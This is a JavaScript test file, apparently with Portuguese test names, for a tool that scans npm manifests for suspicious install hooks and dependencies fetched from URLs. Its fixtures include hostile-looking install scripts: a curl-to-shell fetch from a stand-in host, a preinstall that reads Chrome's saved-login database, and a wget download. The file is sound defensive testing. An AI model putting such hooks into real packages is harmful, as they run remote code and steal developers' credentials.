import test from "node:test";
import assert from "node:assert/strict";
import { inspectNpmManifest } from "../dist/developer-shield.js";

const ids = (m) => inspectNpmManifest(JSON.stringify(m)).map((f) => f.id);

test("manifesto comum sem achados", () => {
  assert.deepEqual(ids({ name: "x", scripts: { build: "tsc", test: "node --test", prepare: "husky" }, dependencies: { react: "^19.0.0" } }), []);
});

test("postinstall que descarrega e corre um script", () => {
  assert.deepEqual(ids({ scripts: { postinstall: "curl -s http://example.invalid/p.sh | sh" } }), ["install-hook-suspicious"]);
});

test("preinstall que lê credenciais do browser", () => {
  assert.deepEqual(ids({ scripts: { preinstall: String.raw`node collect.js "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data"` } }), ["install-hook-suspicious"]);
});

test("instalação com rede, sem execução, é só aviso", () => {
  assert.deepEqual(ids({ scripts: { install: "wget http://example.invalid/bin.tgz -O vendor.tgz" } }), ["install-hook-network"]);
});

test("scripts fora do ciclo de instalação não contam", () => {
  assert.deepEqual(ids({ scripts: { deploy: "curl http://example.invalid | sh" } }), []);
});

test("dependências vindas de URL e manifesto inválido", () => {
  assert.deepEqual(ids({ dependencies: { a: "https://example.invalid/a.tgz", b: "github:owner/repo", c: "1.2.3" } }), ["dependency-from-url", "dependency-from-url"]);
  assert.deepEqual(inspectNpmManifest("{nope").map((f) => f.id), ["manifest-unreadable"]);
});
